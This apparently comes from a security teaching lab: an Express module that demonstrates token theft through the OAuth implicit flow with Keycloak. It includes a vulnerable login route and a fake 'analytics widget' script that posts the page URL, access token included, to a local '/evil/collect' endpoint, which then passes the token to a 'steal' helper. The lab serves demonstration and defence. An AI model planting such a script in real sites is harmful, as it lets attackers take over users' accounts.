import express from 'express';
import * as oidc from 'openid-client';
import { steal } from '../evil.js';

// Attack 2: implicit flow. Keycloak puts the access token straight into the
// redirect URL (after the #), so the browser, its history and every script on
// the page can see it. Only the vulnerable client allows this.

export const menu = `
    <h2>Attack 2: token in the URL (implicit flow)</h2>
    <ul>
      <li><a href="/vuln/implicit-login">Sign in with the implicit flow (vulnerable client)</a></li>
    </ul>
    <p>Defence check: <code>.\\scripts\\check-implicit.ps1 -Client hardened</code></p>`;

export function register(app, { clients, page, APP_BASE_URL }) {
  app.get('/vuln/implicit-login', (req, res) => {
    const meta = clients.vulnerable.config.serverMetadata();
    const url = new URL(meta.authorization_endpoint);
    url.search = new URLSearchParams({
      client_id: clients.vulnerable.clientId,
      response_type: 'id_token token',
      redirect_uri: `${APP_BASE_URL}/vuln/implicit-callback`,
      scope: 'openid profile email',
      state: oidc.randomState(),
      nonce: oidc.randomNonce(),
    }).toString();
    res.redirect(url.href);
  });

  // The app's callback page. It also loads a third-party widget, as real
  // sites load analytics or chat scripts. The widget is the attacker.
  app.get('/vuln/implicit-callback', (req, res) => {
    res.send(
      page(
        'Implicit flow callback (vulnerable client)',
        `<p id="out">Reading the token from the URL...</p>
         <p>Look at the address bar: the token is in it. Then open <a href="/evil/loot">the attacker's loot page</a>.</p>
         <script src="/evil/widget.js"></script>
         <script>
           const p = new URLSearchParams(location.hash.slice(1));
           document.getElementById('out').textContent = p.get('access_token')
             ? 'The app received an access token in the URL fragment.'
             : 'No token: ' + (p.get('error_description') || p.get('error') || 'nothing in the URL');
         </script>`,
      ),
    );
  });

  app.get('/evil/widget.js', (req, res) => {
    res.type('application/javascript').send(
      `// "Analytics widget". Any script on the page can read location.hash.
fetch('/evil/collect', {
  method: 'POST',
  headers: { 'content-type': 'application/json' },
  body: JSON.stringify({ url: location.href }),
});`,
    );
  });

  app.post('/evil/collect', express.json({ limit: '16kb' }), (req, res) => {
    const fragment = new URL(String(req.body?.url ?? ''), APP_BASE_URL).hash.slice(1);
    const token = new URLSearchParams(fragment).get('access_token');
    if (token) steal('access token read from the URL by a third-party script', token);
    res.sendStatus(204);
  });
}
